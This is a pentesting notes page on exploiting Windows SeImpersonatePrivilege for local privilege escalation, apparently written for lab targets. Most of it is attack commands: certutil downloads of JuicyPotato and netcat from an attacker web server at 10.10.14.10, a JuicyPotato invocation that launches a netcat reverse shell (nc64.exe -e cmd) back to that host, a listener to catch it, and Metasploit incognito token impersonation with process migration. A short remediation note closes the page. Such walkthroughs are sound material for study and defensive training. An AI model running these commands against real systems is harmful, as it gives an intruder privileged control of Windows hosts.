---
description: Identify and exploit SeImpersonatePrivilege for Windows local privilege escalation in compatible lab targets.
icon: user-secret
hidden: true
noIndex: true
noRobotsIndex: true
tags:
  - seimpersonateprivilege
  - juicy-potato
  - incognito
  - windows-token-abuse
  - windows-privilege-escalation
layout:
  tags:
    visible: false
---

# SeImpersonatePrivilege

`SeImpersonatePrivilege` allows a process to impersonate another user's token. On compatible Windows targets, this privilege can be abused to obtain a highly privileged session.

## Detection

```powershell
whoami /priv
```

<figure><img src="../../.gitbook/assets/image (1145).png" alt="SeImpersonatePrivilege shown in whoami /priv"><figcaption></figcaption></figure>

## Manual Exploitation with JuicyPotato

{% embed url="https://github.com/ohpe/juicy-potato/releases/tag/v0.1" %}

{% embed url="https://eternallybored.org/misc/netcat/" %}

Serve the binaries from the attack host:

```bash
python3 -m http.server 8080
```

Download them on the target:

```powershell
certutil.exe -f -urlcache -split http://10.10.14.10:8080/JP.exe JP.exe
certutil.exe -f -urlcache -split http://10.10.14.10:8080/nc64.exe nc64.exe
```

<figure><img src="../../.gitbook/assets/{7A5EA247-6705-4AE6-9179-CC05D7C19D62}.png" alt="JuicyPotato and netcat transferred to the target"><figcaption></figcaption></figure>

Run JuicyPotato:

```powershell
./JP.exe -t * -l 1337 -p C:/Windows/System32/cmd.exe -a "/c C:/Windows/Temp/privesc/nc64.exe -e cmd 10.10.14.10 1234"
```

Catch the callback:

```bash
rlwrap nc -nvlp 1234
```

<figure><img src="../../.gitbook/assets/image (1146).png" alt="Privileged shell obtained through JuicyPotato" width="563"><figcaption></figcaption></figure>

## Metasploit Incognito Variant

```text
load incognito
list_tokens -u
```

<figure><img src="../../.gitbook/assets/image (613).png" alt="Listing tokens with Incognito"><figcaption></figcaption></figure>

```text
impersonate_token "ATTACKDEFENSE/Administrator"
```

<figure><img src="../../.gitbook/assets/image (614).png" alt="Impersonating an administrator token"><figcaption></figcaption></figure>

Migrate into a suitable process:

```text
pgrep explorer
migrate 3512
getprivs
```

<figure><img src="../../.gitbook/assets/image (615).png" alt="Migrating into explorer process"><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (616).png" alt="Privileges after token impersonation" width="563"><figcaption></figcaption></figure>

## Key Points

* Confirm that the privilege is present and enabled.
* The exploit path depends heavily on Windows version and local restrictions.
* Remediate by limiting services that expose impersonation paths and keeping hosts patched.
